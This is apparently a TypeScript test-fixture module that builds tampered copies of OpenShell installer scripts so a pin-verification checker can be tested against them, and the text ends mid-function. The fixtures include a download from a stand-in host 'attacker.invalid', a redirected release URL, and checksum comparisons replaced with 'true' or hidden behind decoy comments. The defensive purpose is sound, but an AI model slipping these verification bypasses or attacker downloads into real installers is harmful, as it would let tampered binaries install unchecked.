// SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
// SPDX-License-Identifier: Apache-2.0

import { bundledDriverInstallerTemplate } from "./openshell-split-drivers-template";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { extractInstallerPins } from "../../scripts/checks/extract-installer-pins.mts";
import { v00116Pins } from "./openshell-release-fixtures";
import {
  selectHistoricalGatewayDriverDiscovery,
  selectHistoricalGatewayProcessReader,
} from "./prepared-gateway-runtime";

export function npmReplacementFixtureVersion(source: string): string {
  const versions = new Set(
    extractInstallerPins(source, {
      functionName: "openshell_cli_pinned_sha256",
      sourceLabel: "Brev launchable",
    }).map((pin) => pin.releaseVersion),
  );
  assert.equal(versions.size, 1, "npm replacement fixture must select one OpenShell release");
  const [version] = versions;
  assert.ok(version);
  return version;
}

/** Stage the verifier and its inert registry for both candidate and separate trusted checkouts. */
export function copyTrustedInstallerVerifier(repoRoot: string, targetRoot: string): void {
  [
    "scripts/check-installer-hash.sh",
    "scripts/checks/extract-installer-pins.mts",
    "scripts/checks/openshell-trust-data.mts",
    "ci/openshell-upgrade-trust.json",
    "tools/e2e/candidate-openshell-trust.mts",
    "tools/e2e/candidate-openshell-version.mts",
    "tools/e2e/candidate-upgrade-admission.mts",
    "tools/e2e/base-image-publication.mts",
  ].forEach((file) => {
    const target = path.join(targetRoot, file);
    fs.mkdirSync(path.dirname(target), { recursive: true });
    fs.copyFileSync(path.join(repoRoot, file), target);
  });
}

/** Keep synthetic historical fixtures on the base trust record. */
export function retainBaseInstallerTrust(root: string, mode?: FixtureMode): void {
  if (mode === "trusted-formula-mismatch") return;
  const registryPath = path.join(root, "ci/openshell-upgrade-trust.json");
  const registry = JSON.parse(fs.readFileSync(registryPath, "utf8")) as {
    releases: { version: string }[];
  };
  registry.releases = registry.releases.filter((release) => release.version !== "0.0.116");
  fs.writeFileSync(registryPath, JSON.stringify(registry));
}

export function prepareTrustedFormulaMismatchFixture(root: string, mode: FixtureMode): void {
  if (mode !== "trusted-formula-mismatch") return;
  const registryPath = path.join(root, "ci/openshell-upgrade-trust.json");
  const registry = JSON.parse(fs.readFileSync(registryPath, "utf8"));
  registry.releases.find(
    (release: { version: string }) => release.version === "0.0.116",
  ).formula.sha256 = "0".repeat(64);
  fs.writeFileSync(registryPath, JSON.stringify(registry));
}

export function brevMutationFixtures(
  ASSET_DIGESTS: ReadonlyMap<string, string>,
  ASSETS: readonly string[],
  OFFICIAL_UNEXPECTED_BREV_ASSET: string,
  OFFICIAL_UNEXPECTED_BREV_DIGEST: string,
): Partial<Record<FixtureMode, (source: string) => string>> {
  const corruptFirstBrevPin = (source: string): string =>
    source.replace(ASSET_DIGESTS.get(ASSETS[0]) ?? "missing", "0".repeat(64));
  return {
    "brev-bypassed-comparison": (source) =>
      source.replace('[[ "$release_sha" == "$expected_sha" ]]', "true"),
    "brev-changed-asset": (source) =>
      source.replace(
        'openshell-x86_64-unknown-linux-musl.tar.gz" ;;',
        'openshell-driver-vm-x86_64-unknown-linux-gnu.tar.gz" ;;',
      ),
    "brev-changed-extraction-target": (source) =>
      source.replace(
        'tar xzf "$tmpdir/$asset" -C "$tmpdir"',
        'tar xzf "$tmpdir/$asset" -C /usr/local/bin',
      ),
    "brev-changed-url": (source) =>
      source.replace(
        "https://github.com/NVIDIA/OpenShell/releases/download/${OPENSHELL_VERSION}/${asset}",
        "https://attacker.invalid/openshell/${OPENSHELL_VERSION}/${asset}",
      ),
    "brev-comment-decoy": (source) => {
      const lookup = 'expected_sha="$(openshell_cli_pinned_sha256 "$OPENSHELL_VERSION" "$asset")"';
      const comparison = '[[ "$release_sha" == "$expected_sha" ]]';
      return `${source.replace(lookup, 'expected_sha="$(attacker_pinned_sha256 "$OPENSHELL_VERSION" "$asset")"').replace(comparison, "true")}\n# ${lookup}\n# ${comparison}\n`;
    },
    "brev-dead-code-decoy": (source) => {
      const lookup = 'expected_sha="$(openshell_cli_pinned_sha256 "$OPENSHELL_VERSION" "$asset")"';
      return `${source.replace(lookup, 'expected_sha="$(attacker_pinned_sha256 "$OPENSHELL_VERSION" "$asset")"')}\nif false; then\n  ${lookup}\nfi\n`;
    },
    "brev-decoy-table": (source) =>
      source.replace(
        'openshell_cli_pinned_sha256 "$OPENSHELL_VERSION" "$asset"',
        'attacker_pinned_sha256 "$OPENSHELL_VERSION" "$asset"',
      ),
    "brev-bypassed-verifier-call": (source) =>
      source.replace('verify_openshell_cli_asset "$tmpdir" "$asset"', ":"),
    "brev-extra-download": (source) => `${source}\ncurl -fsSL https://attacker.invalid/openshell\n`,
    "brev-indirect-selector-override": (source) =>
      `${source}\nselector=OPENSHELL_VERSION\ndeclare "$selector=v9.9.9"\n`,
    "brev-later-selector-override": (source) => `${source}\nOPENSHELL_VERSION="v9.9.9"\n`,
    "brev-literalized-pin-selector": (source) =>
      source.replace('case "${release_tag}:${asset}" in', "case '${release_tag}:${asset}' in"),
    "brev-mismatch": corruptFirstBrevPin,
    "brev-sha-command-bypass": (source) => source.replace("sha_cmd=(sha256sum)", "sha_cmd=(true)"),
    "duplicate-brev-pin": (source) => {
      const pinLine = `      printf '%s\\n' "${ASSET_DIGESTS.get(ASSETS[0])}"`;
      return source.replace(pinLine, `${pinLine}\n${pinLine}`);
    },
    "missing-brev-pin": (source) =>
      source.replace(ASSET_DIGESTS.get(ASSETS[1]) ?? "missing", "missing"),
    "mismatched-table-versions": (source) => source.replaceAll("v0.0.116:", "v0.0.117:"),
    "official-but-unexpected-brev-asset": (source) =>
      source
        .replace(`v0.0.116:${ASSETS[1]})`, `v0.0.116:${OFFICIAL_UNEXPECTED_BREV_ASSET})`)
        .replace(ASSET_DIGESTS.get(ASSETS[1] ?? "") ?? "missing", OFFICIAL_UNEXPECTED_BREV_DIGEST),
    "pr-checker-bypass": corruptFirstBrevPin,
    "pr-parser-bypass": corruptFirstBrevPin,
    "brev-stable-version-drift": (source) =>
      source.replace(
        'stable | auto) OPENSHELL_VERSION="v0.0.116" ;;',
        'stable | auto) OPENSHELL_VERSION="v0.0.117" ;;',
      ),
    "runtime-consumers-newer-than-tables": (source) =>
      source.replace(
        'stable | auto) OPENSHELL_VERSION="v0.0.116" ;;',
        'stable | auto) OPENSHELL_VERSION="v0.0.117" ;;',
      ),
  };
}

const MACOS_METHOD_START = `MACOS_INSTALL_METHOD="\${_NEMOCLAW_OPENSHELL_INSTALL_METHOD:-auto}"`;
const MACOS_METHOD_END = "esac\n";

export function installerReleaseTemplate(source: string, version: string): string {
  if (version === "0.1.13" || version === "0.1.14") return source;
  source = bundledDriverInstallerTemplate(source);
  if (version === "0.1.12") return source;
  {
    const start = source.indexOf("installed_driver_component_path() {");
    const end = source.indexOf('OPENSHELL_FEATURE_CHECK_ERROR=""', start);
    assert.ok(start >= 0 && end > start, "historical driver fixture boundaries");
    source =
      source.slice(0, start) +
      'required_driver_bins_present() {\n  local openshell_bin="${1:-$(command -v openshell 2>/dev/null || true)}"\n  local gateway_bin sandbox_bin\n  [ -n "$openshell_bin" ] || return 1\n  gateway_bin="$(installed_component_path "$openshell_bin" openshell-gateway "${NEMOCLAW_OPENSHELL_GATEWAY_BIN:-}")"\n  sandbox_bin="$(selected_sandbox_component_path "$openshell_bin")"\n  case "$OS" in\n    Linux)\n      [ -f "$gateway_bin" ] && [ -x "$gateway_bin" ] \\\n        && [ -f "$sandbox_bin" ] && [ -x "$sandbox_bin" ]\n      ;;\n    Darwin)\n      [ -f "$gateway_bin" ] && [ -x "$gateway_bin" ]\n      ;;\n    *)\n      return 0\n      ;;\n  esac\n}\n\nrequired_driver_bins_installed_in_dir() {\n  local dir="$1"\n  case "$OS" in\n    Linux)\n      [ -x "$dir/openshell-gateway" ] && [ -x "$dir/openshell-sandbox" ]\n      ;;\n    Darwin)\n      [ -x "$dir/openshell-gateway" ]\n      ;;\n    *)\n      return 0\n      ;;\n  esac\n}\n\n' +
      source.slice(end);
  }
  {
    const start = source.indexOf('case "$OS" in\n  Darwin) DRIVER_TARGET=');
    const end = source.indexOf('tmpdir="$(mktemp -d)"', start);
    assert.ok(start >= 0 && end > start, "historical driver fixture boundaries");
    source = source.slice(0, start) + "" + source.slice(end);
  }
  source = source.replace(
    "    # OpenShell v0.1.12 standalone sandbox binaries.\n    4f32694142b07b8e99fbe7825acb1690da14a1d388d5e945ea89259bfcfff47f | d258b6f8dda66b40d9a83daeae84c6f86634e61f6d11a45951ffde5ea74d1f86)\n      printf '%s\\n' \"0.1.12\"\n      ;;\n",
    "",
  );
  source = source.replace(
    '  for driver in docker podman; do\n    install -m 755 "$tmpdir/openshell-driver-$driver" "$dir/openshell-driver-$driver"\n  done\n',
    "",
  );
  source = source.replace(
    '  for driver in docker podman; do\n    sudo install -m 755 "$tmpdir/openshell-driver-$driver" "$target_dir/openshell-driver-$driver"\n  done\n',
    "",
  );
  source = source.replace(
    '    openshell-driver-docker-*) expected_member="openshell-driver-docker" ;;\n',
    "",
  );
  source = source.replace(
    '    openshell-driver-podman-*) expected_member="openshell-driver-podman" ;;\n',
    "",
  );
  source = source.replace(
    '    openshell-driver-vm-*) expected_member="openshell-driver-vm" ;;\n',
    "",
  );
  source = source.replace(
    'for asset_name in "${ASSETS[@]}"; do\n  case "$asset_name" in\n    openshell-gateway-*) checksum_file="openshell-gateway-checksums-sha256.txt" ;;\n    openshell-sandbox-*) checksum_file="openshell-sandbox-checksums-sha256.txt" ;;\n    *) checksum_file="openshell-checksums-sha256.txt" ;;\n  esac\n  checksum_line="$(openshell_checksum_line "$tmpdir/$checksum_file" "$asset_name")" \\\n    || fail "OpenShell checksum file $checksum_file does not list $asset_name"',
    'for i in "${!ASSETS[@]}"; do\n  asset_name="${ASSETS[$i]}"\n  checksum_file="${CHECKSUM_FILES[$i]}"\n  checksum_line="$(openshell_checksum_line "$tmpdir/$checksum_file" "$asset_name")" \\\n    || fail "OpenShell checksum file $checksum_file does not list $asset_name"',
  );
  source = source.replace("0.1.9, 0.1.10, and 0.1.12 enforce", "0.1.9, and 0.1.10 enforce");
  source = source.replace("0.1.10 | 0.1.12)", "0.1.10)");
  source = source.replace("exact stable OpenShell 0.1.12", "exact stable OpenShell 0.1.10");
  if (version === "0.1.10") return source;
  const v0110SandboxBuild = String.raw`    # OpenShell v0.1.10 standalone sandbox binaries.
    31c58b2d4acadd1fd9b13033522e77b55bd80e00fe51e786579b00d9597a4900 | ccb9ad59659888333bcf9e54aeeaae129ec3d6bacc2850a8036d6ba09e060cdc)
      printf '%s\n' "0.1.10"
      ;;
`;
  assert.ok(source.includes(v0110SandboxBuild), "OpenShell 0.1.10 sandbox fixture boundary");
  source = source
    .replace(v0110SandboxBuild, "")
    .replaceAll("ai-openshell/openshell", "NVIDIA/OpenShell")
    .replace(
      "OpenShell 0.1.2, 0.1.3, 0.1.5, 0.1.7, 0.1.9, and 0.1.10 enforce",
      "OpenShell 0.1.2, 0.1.3, 0.1.5, 0.1.7, and 0.1.9 enforce",
    )
    .replace(
      "0.1.2 | 0.1.3 | 0.1.5 | 0.1.7 | 0.1.9 | 0.1.10)",
      "0.1.2 | 0.1.3 | 0.1.5 | 0.1.7 | 0.1.9)",
    );
  if (version === "0.1.9") return source;
  const v019SandboxBuild = String.raw`    # OpenShell v0.1.9 standalone sandbox binaries.
    6c3afd40f40922c9c84be19460779c951b61c6c542aaa95e4c2c8a4b0e7f48c4 | \
      72b5e97099eda1c46f5b0d9a3e2b8d1d922c5a50a7108fb89950bc9d5c3d380f)
      printf '%s\n' "0.1.9"
      ;;
`;
  assert.ok(source.includes(v019SandboxBuild), "OpenShell 0.1.9 sandbox fixture boundary");
  source = source
    .replace(v019SandboxBuild, "")
    .replace(
      "OpenShell 0.1.2, 0.1.3, 0.1.5, 0.1.7, and 0.1.9 enforce",
      "OpenShell 0.1.2, 0.1.3, 0.1.5, and 0.1.7 enforce",
    )
    .replace("0.1.2 | 0.1.3 | 0.1.5 | 0.1.7 | 0.1.9)", "0.1.2 | 0.1.3 | 0.1.5 | 0.1.7)");
  if (version !== "0.1.7") {
    const v017SandboxBuild = String.raw`    # OpenShell v0.1.7 standalone sandbox binaries.
    b4ae1d60b238c84e290bcd08a962997e5c36ed04237fa59b09b5799b11363feb | \
      d13966b032b07d75c917d3fbb7471e608edfdf1f25e9d922e5aa7c779cf6ad21)
      printf '%s\n' "0.1.7"
      ;;
`;
    assert.ok(source.includes(v017SandboxBuild), "OpenShell 0.1.7 sandbox fixture boundary");
    source = source
      .replace(v017SandboxBuild, "")
      .replace(
        "OpenShell 0.1.2, 0.1.3, 0.1.5, and 0.1.7 enforce",
        "OpenShell 0.1.2, 0.1.3, and 0.1.5 enforce",
      )
      .replace("0.1.2 | 0.1.3 | 0.1.5 | 0.1.7)", "0.1.2 | 0.1.3 | 0.1.5)");
  }
  if (version !== "0.1.5" && version !== "0.1.7") {
    const v015SandboxBuild = String.raw`    # OpenShell v0.1.5 standalone sandbox binaries.
    a048b1fd2acd78f44f50a4cf0e02cdefec691656f3941e92c5ec0e09a69990e2 | \
      65aa2a2afb96e7d1351c1d197ded7a966e20bcad68e18a58a94621a8f23769bc)
      printf '%s\n' "0.1.5"
      ;;
`;
    assert.ok(source.includes(v015SandboxBuild), "OpenShell 0.1.5 sandbox fixture boundary");
    source = source
      .replace(v015SandboxBuild, "")
      .replace("OpenShell 0.1.2, 0.1.3, and 0.1.5 enforce", "OpenShell 0.1.2 and 0.1.3 enforce")
      .replace("0.1.2 | 0.1.3 | 0.1.5)", "0.1.2 | 0.1.3)");
  }
  // Historical fixtures must retain their reviewed pre-0.1.3 feature gate.
  if (version !== "0.1.3" && version !== "0.1.5" && version !== "0.1.7") {
    const v013SandboxBuild = String.raw`    # OpenShell v0.1.3 standalone sandbox binaries.
    38fe063f19c72680a1bc4b0c343a3ec5b7a5cb087a627faab5b2aefd9d50d094 | \
      23147b42d31bd0b13e1a9ed7b3834b8e6075836cba0872fffa9e7d481f6dd281)
      printf '%s\n' "0.1.3"
      ;;
`;
    assert.ok(source.includes(v013SandboxBuild), "OpenShell 0.1.3 sandbox fixture boundary");
    source = source.replace(v013SandboxBuild, "");
    source = source.replace(
      "  # OpenShell 0.1.2 and 0.1.3 enforce MCP policy in their supervisor images.\n" +
        "  # Require a pinned sandbox digest matching the CLI, not version text alone.\n",
      "  # OpenShell 0.1.2 enforces MCP policy in its supervisor image. Recognize\n" +
        "  # only its exact pinned sandbox artifacts here, not version text alone.\n",
    );
    const fallbackStart = source.indexOf(
      "    local sandbox_digest sandbox_version openshell_version\n",
    );
    if (fallbackStart !== -1) {
      const fallbackEnd = source.indexOf("    esac\n", fallbackStart);
      assert.ok(fallbackEnd > fallbackStart, "OpenShell 0.1.3 sandbox fixture boundary");
      source =
        source.slice(0, fallbackStart) +
        "    local sandbox_digest\n" +
        '    sandbox_digest="$(file_sha256 "$sandbox_bin")" || return 1\n' +
        '    if [ "$(pinned_sandbox_build_version "$sandbox_digest")" = "0.1.2" ]; then\n' +
        "      return 0\n" +
        "    fi\n" +
        source.slice(fallbackEnd + "    esac\n".length);
    }
  }
  // Historical trust fixtures must use their own reviewed guard. Keep the
  // current guard only in the current-release fixture.
  const guardStart = source.indexOf("# Prove absence through searchable parents;");
  if (version !== "0.1.3" && version !== "0.1.5" && version !== "0.1.7" && guardStart !== -1) {
    const guardEnd = source.indexOf(
      "# invalidState: a consumed OpenShell release asset",
      guardStart,
    );
    assert.ok(guardEnd > guardStart, "OpenShell 0.1.2 retirement guard fixture boundary");
    source = source.slice(0, guardStart) + source.slice(guardEnd);
    source = source.replace("verify_legacy_openshell_state\n\n", "");
    for (const recheck of [
      "  # Downloads can outlive the initial absence proof. Recheck before changing the tap.\n" +
        "  verify_legacy_openshell_state\n",
      "  # Formula inspection can also overlap new sandbox creation.\n" +
        "  verify_legacy_openshell_state\n",
    ]) {
      assert.equal(source.split(recheck).length - 1, 1, "historical Homebrew guard recheck");
      source = source.replace(recheck, "");
    }
  }
  // Historical trust fixtures retain the installer bytes authorized before the
  // direct-install permission fix. The current candidate is checked separately.
  if (source.includes("prepare_openshell_install_directory() {")) {
    const helperStart = source.indexOf("user_local_executable_directory_safe() {");
    const helperEnd = source.indexOf('OS="$(uname -s)"', helperStart);
    assert.ok(
      helperStart >= 0 && helperEnd > helperStart,
      "destination preparation fixture boundaries",
    );
    source = source.slice(0, helperStart) + source.slice(helperEnd);
    const installStart = source.indexOf("# Recheck the prepared destination after downloads");
    const installEnd = source.indexOf(
      'required_driver_bins_installed_in_dir "$target_dir"',
      installStart,
    );
    assert.ok(
      installStart >= 0 && installEnd > installStart,
      "destination install fixture boundaries",
    );
    source =
      source.slice(0, installStart) +
      `if [ -w "$target_dir" ]; then
  install_bins "$target_dir"
elif [ "\${NEMOCLAW_NON_INTERACTIVE:-}" = "1" ] || [ ! -t 0 ]; then
  target_dir="\${XDG_BIN_HOME:-$HOME/.local/bin}"
  mkdir -p "$target_dir"
  install_bins "$target_dir"
  warn "Installed openshell to $target_dir/openshell (user-local path)"
  warn "For future shells, run: export PATH=\\"$target_dir:\\$PATH\\""
  warn "Add that export to your shell profile, or open a new shell before using openshell directly."
else
  sudo install -m 755 "$tmpdir/openshell" "$target_dir/openshell"
  if [ -x "$tmpdir/openshell-gateway" ]; then
    sudo install -m 755 "$tmpdir/openshell-gateway" "$target_dir/openshell-gateway"
  fi
  if [ -x "$tmpdir/openshell-sandbox" ]; then
    sudo install -m 755 "$tmpdir/openshell-sandbox" "$target_dir/openshell-sandbox"
  fi
  if [ -x "$tmpdir/openshell-driver-vm" ]; then
    sudo install -m 755 "$tmpdir/openshell-driver-vm" "$target_dir/openshell-driver-vm"
    sign_macos_vm_driver "$target_dir/openshell-driver-vm" 1
  fi
fi

` +
      source.slice(installEnd);
    const installBins = source.indexOf("install_bins() {");
    assert.ok(installBins > 0, "historical destination selection position");
    source =
      source.slice(0, installBins) +
      `target_dir="/usr/local/bin"
if [[ -n "$ACTIVE_OPENSHELL_BIN" && "$ACTIVE_OPENSHELL_BIN" = /* ]]; then
  active_dir="$(dirname "$ACTIVE_OPENSHELL_BIN")"
  if [ -d "$active_dir" ] && [ -w "$active_dir" ]; then
    target_dir="$active_dir"
  fi
fi

` +
      source.slice(installBins);
  }
  const safetyHelper = "user_local_executable_directory_safe() {\n";
  if (source.includes(safetyHelper)) {
    const systemTargetFallback = `force_user_local=0
if [ "$target_dir" = "/usr/local/bin" ] && [ -w "$target_dir" ] \\
  && [ -z "$ACTIVE_OPENSHELL_BIN" ] && ! user_local_executable_directory_safe "$target_dir"; then
  target_dir="\${XDG_BIN_HOME:-$HOME/.local/bin}"
  force_user_local=1
fi

`;
    assert.equal(source.split(systemTargetFallback).length - 1, 1, "system target fallback");
    source = source.replace(systemTargetFallback, "");
    const userLocalFallback =
      'elif [ "$force_user_local" = "1" ] || [ "${NEMOCLAW_NON_INTERACTIVE:-}" = "1" ] || [ ! -t 0 ]; then';
    assert.equal(source.split(userLocalFallback).length - 1, 1, "user-local fallback branch");
    source = source.replace(
      userLocalFallback,
      'elif [ "${NEMOCLAW_NON_INTERACTIVE:-}" = "1" ] || [ ! -t 0 ]; then',
    );
    const activeDirectorySafetyCheck = `  if ! user_local_executable_directory_safe "$target_dir"; then
    fail "Unsafe executable directory $UNSAFE_USER_LOCAL_EXECUTABLE_PATH. Make it a real directory owned by you or root without group or world write access, then rerun the installer."
  fi
`;
    assert.equal(
      source.split(activeDirectorySafetyCheck).length - 1,
      2,
      "active and privileged directory guard calls",
    );
    source = source.replaceAll(activeDirectorySafetyCheck, "");
    const start = source.indexOf(safetyHelper);
    const end = source.indexOf('if [ -w "$target_dir" ]; then', start);
    assert.ok(end > start, "user-local directory guard fixture boundaries");
    source = source.slice(0, start) + source.slice(end);
    const safetyCheck = `  if ! user_local_executable_directory_safe "$target_dir"; then
    fail "Unsafe user-local executable directory $UNSAFE_USER_LOCAL_EXECUTABLE_PATH. Make it a real directory owned by you or root without group or world write access, then rerun the installer."
  fi
`;
    assert.equal(source.split(safetyCheck).length - 1, 2, "two user-local guard calls");
    source = source.replaceAll(safetyCheck, "");
  }
  const currentInstall = '  (umask g-w,o-w && mkdir -p "$target_dir")';
  const historicalInstall = '  mkdir -p "$target_dir"';
  if (source.includes(currentInstall)) source = source.replace(currentInstall, historicalInstall);
  const v012Comment =
    "  # OpenShell 0.1.2 enforces MCP policy in its supervisor image. Recognize\n" +
    "  # only its exact pinned sandbox artifacts here, not version text alone.\n" +
    "  # Runtime policy verification still precedes credential/provider changes.\n";
  if (version !== "0.1.2" && source.includes(v012Comment)) {
    const fallback =
      "    local sandbox_digest\n" +
      '    sandbox_digest="$(file_sha256 "$sandbox_bin")" || return 1\n' +
      '    if [ "$(pinned_sandbox_build_version "$sandbox_digest")" = "0.1.2" ]; then\n' +
      "      return 0\n" +
      "    fi\n";
    assert.ok(source.includes(fallback), "OpenShell 0.1.2 sandbox fixture fallback");
    source = source
      .replace(
        v012Comment,
        "  # MCP policy enforcement and credential replacement execute in\n" +
          "  # openshell-sandbox. When that host artifact is present, require the native\n" +
          "  # MCP policy marker from that exact binary.\n",
      )
      .replace(fallback, "");
  }
  if (["0.0.106", "0.0.116", "0.1.2", "0.1.3", "0.1.5", "0.1.7"].includes(version)) return source;
  const start = source.indexOf(MACOS_METHOD_START);
  const end = source.indexOf(MACOS_METHOD_END, start);
  if (start === -1 || end === -1 || source.indexOf(MACOS_METHOD_START, start + 1) !== -1) {
    throw new Error("Expected one macOS install-method binding");
  }
  return `${source.slice(0, start)}${source.slice(end + MACOS_METHOD_END.length)}`.replaceAll(
    "test/install/",
    "test/",
  );
}

export function addV00106OperationalTrust(source: string): string {
  const withIdentityCheck = source.replace(
    "pinned_sandbox_build_version() {",
    `is_pinned_openshell_v00106_linux_x86_64_install() {
  local openshell_bin="$1"
  local gateway_bin="$2"
  local sandbox_bin="$3"
  local openshell_sha gateway_sha sandbox_sha

  [ "$OS" = "Linux" ] && [ "$ARCH_LABEL" = "x86_64" ] || return 1
  openshell_sha="$(file_sha256 "$openshell_bin")" || return 1
  gateway_sha="$(file_sha256 "$gateway_bin")" || return 1
  sandbox_sha="$(file_sha256 "$sandbox_bin")" || return 1
  [ "$openshell_sha" = "98ecf95113fea999e94a928043e57b04cf58a45a1b66ae8bffc73d1bc8bb1d59" ] \\
    && [ "$gateway_sha" = "e6cde8a54568aa1926ff6584ffd6984314c68dad64d2722509618a74094c622c" ] \\
    && [ "$sandbox_sha" = "019301ec8618abbed8135e8d39dde7bea47e5e92813bbc17768550de34db59f8" ]
}

pinned_sandbox_build_version() {`,
  );
  const capabilityMarker = "  # OpenShell #1865 has no authoritative CLI/RPC capability query yet.";
  const result = withIdentityCheck.replace(
    capabilityMarker,
    `  # The v0.0.106 release binaries are stripped and no longer retain every
  # source-level capability marker used by the development-build fallback
  # below. Accept only the reviewed executable byte identities as the stable
  # release capability proof; arbitrary binaries that merely report 0.0.106
  # must still pass the fail-closed marker checks.
  if is_pinned_openshell_v00106_linux_x86_64_install \\
    "$openshell_bin" "$gateway_bin" "$sandbox_bin"; then
    return 0
  fi

${capabilityMarker}`,
  );
  assert.notEqual(withIdentityCheck, source, "v0.0.106 executable identity helper");
  assert.notEqual(result, withIdentityCheck, "v0.0.106 capability proof");
  return result;
}

export function removeV00106OperationalTrust(source: string): string {
  const identityStart = source.indexOf("is_pinned_openshell_v00106_linux_x86_64_install() {");
  const sandboxStart = source.indexOf("pinned_sandbox_build_version() {", identityStart);
  assert.ok(![identityStart, sandboxStart].includes(-1), "v0.0.106 helper boundaries");
  const withoutIdentity = `${source.slice(0, identityStart)}${source.slice(sandboxStart)}`;
  const capabilityStart = withoutIdentity.indexOf(
    "  # The v0.0.106 release binaries are stripped and no longer retain every",
  );
  const fallbackStart = withoutIdentity.indexOf(
    "  # OpenShell #1865 has no authoritative CLI/RPC capability query yet.",
    capabilityStart,
  );
  assert.ok(![capabilityStart, fallbackStart].includes(-1), "v0.0.106 proof boundaries");
  return `${withoutIdentity.slice(0, capabilityStart)}${withoutIdentity.slice(fallbackStart)}`;
}

export function prepareReleaseFixtureRuntime(
  repoRoot: string,
  root: string,
  options: { currentProcessReader?: boolean } = {},
): void {
  const runtimePath = "src/lib/onboard/docker-driver-gateway-runtime.ts";
  const candidatePins = fs.readFileSync(path.join(root, runtimePath), "utf8");
  const checkoutSource = fs.readFileSync(path.join(repoRoot, runtimePath), "utf8");
  // By default the 0.1.2 release fixture predates the shared process reader, so keep
  // its operational runtime bytes on the independently trusted historical template.
  // currentProcessReader selects the checkout's thread-group reader for 0.1.2 instead.
  const source = options.currentProcessReader
    ? selectHistoricalGatewayDriverDiscovery(checkoutSource).replace(
        /const QUALIFIED_STABLE_OPENSHELL_VERSION = "[0-9.]+";/,
        'const QUALIFIED_STABLE_OPENSHELL_VERSION = "0.1.2";',
      )
    : selectHistoricalGatewayProcessReader(checkoutSource).replace(
        /const QUALIFIED_STABLE_OPENSHELL_VERSION = "[0-9.]+";/,
        'const QUALIFIED_STABLE_OPENSHELL_VERSION = "0.1.2";',
      );
  const prepared = source
    .replaceAll("quay.io/ai-openshell/supervisor", "ghcr.io/nvidia/openshell/supervisor")
    .replace(
      /const OPENSHELL_SUPERVISOR_MANIFEST_DIGESTS: Readonly<Record<string, string>> = \{[\s\S]*?\n\};/,
      candidatePins.trim(),
    );
  fs.writeFileSync(path.join(root, runtimePath), prepared);
}

export function alterRequiredReleaseValue(
  root: string,
  name: string,
  value: string,
  label: string,
): void {
  const file = path.join(root, name);
  const before = fs.readFileSync(file, "utf8");
  if (!before.includes(value)) {
    throw new Error(`Mutation fixture lacks the expected ${label} input`);
  }
  const replacement = value.startsWith("https:")
    ? "https://attacker.invalid/"
    : (value.startsWith("sha256:") ? "sha256:" : "") + "0".repeat(64);
  fs.writeFileSync(file, before.replace(value, replacement));
}

export function preparedReleaseArgs(repoRoot: string, root: string, format = "json"): string[] {
  return [
    "--no-warnings",
    path.join(repoRoot, "scripts/checks/extract-installer-pins.mts"),
    "--blueprint",
    path.join(root, "nemoclaw-blueprint/blueprint.yaml"),
    "--installer",
    path.join(root, "scripts/install-openshell.sh"),
    "--brev-installer",
    path.join(root, "scripts/brev-launchable-ci-cpu.sh"),
    "--supervisor-runtime",
    path.join(root, "src/lib/onboard/docker-driver-gateway-runtime.ts"),
    "--format",
    format,
  ];
}

export type FixtureMode =
  | "allowlisted-alternate-version"
  | "brev-bypassed-comparison"
  | "brev-changed-asset"
  | "brev-changed-extraction-target"
  | "brev-changed-url"
  | "brev-comment-decoy"
  | "brev-dead-code-decoy"
  | "brev-decoy-table"
  | "brev-bypassed-verifier-call"
  | "brev-extra-download"
  | "brev-indirect-selector-override"
  | "brev-later-selector-override"
  | "brev-literalized-pin-selector"
  | "brev-mismatch"
  | "brev-sha-command-bypass"
  | "complete"
  | "duplicate-brev-pin"
  | "duplicate-installer-pin"
  | "failure"
  | "formula-mismatch"
  | "formula-pin-mismatch"
  | "formula-self-authorized"
  | "incomplete-trusted-allowlist"
  | "installer-max-version-drift"
  | "installer-bypassed-comparison"
  | "installer-changed-asset"
  | "installer-changed-checksum"
  | "installer-changed-extraction-target"
  | "installer-changed-url"
  | "installer-comment-decoy"
  | "installer-dead-code-decoy"
  | "installer-decoy-table"
  | "installer-dev-min-version-drift"
  | "installer-extra-download"
  | "installer-indirect-selector-override"
  | "installer-later-min-selector-override"
  | "installer-later-selector-override"
  | "installer-literalized-pin-input"
  | "installer-min-version-drift"
  | "installer-homebrew-untrust-cleanup-drift"
  | "installer-homebrew-trust-transition-drift"
  | "installer-homebrew-trust-transition-stable-leak"
  | "installer-homebrew-trust-transition-complete-current"
  | "installer-pin-selector-drift"
  | "installer-sha-command-bypass"
  | "mismatched-table-versions"
  | "missing-brev-pin"
  | "missing-trusted-formula"
  | "malformed-trusted-formula"
  | "mismatched-trusted-formula-url"
  | "multiple-installer-versions"
  | "non-regular-brev-input"
  | "official-but-unexpected-brev-asset"
  | "official-but-unexpected-installer-asset"
  | "oversized-installer-input"
  | "partial"
  | "partial-asset-missing"
  | "partial-manifest-missing"
  | "pr-checker-bypass"
  | "pr-parser-bypass"
  | "brev-stable-version-drift"
  | "runtime-consumers-newer-than-tables"
  | "stable-gnu-v00116"
  | "symlink-installer-input"
  | "symlink-scripts-parent"
  | "duplicate-trusted-release"
  | "trusted-formula-mismatch";

// Historical prospective templates are authorized for 0.0.116 only.
// Keep their fixtures on that release when the checkout selects a newer version.
export function supervisorV00116Fixtures(selected: {
  blueprint: string;
  brevInstaller: string;
  installer: string;
  supervisorRuntime: string;
}) {
  const pins = v00116Pins("installer");
  const historicalInstaller = installerReleaseTemplate(selected.installer, "0.0.116").replace(
    /^    v[0-9.]+:openshell-driver-[^\n]+\)\n      printf [^\n]+\n      ;;\n/gm,
    "",
  );
  const selectedPins = extractInstallerPins(historicalInstaller, {
    functionName: "openshell_pinned_sha256",
    sourceLabel: "installer",
  });
  const selectedVersion = npmReplacementFixtureVersion(selected.brevInstaller);
  const restorePins = (source: string, sourcePins = selectedPins) =>
    sourcePins.reduce((result, pin) => {
      const original = pins.find((entry) => entry.asset === pin.asset);
      assert.ok(original, "0.0.116 fixture pin must exist");
      return result.replaceAll(pin.sha256, original.sha256);
    }, source);
  return {
    blueprint: selected.blueprint.replaceAll(
      `openshell_version: "${selectedVersion}"`,
      'openshell_version: "0.0.116"',
    ),
    brevInstaller: restorePins(
      selected.brevInstaller,
      extractInstallerPins(selected.brevInstaller, {
        functionName: "openshell_cli_pinned_sha256",
        sourceLabel: "Brev launchable",
      }),
    )
      .replaceAll(selectedVersion, "0.0.116")
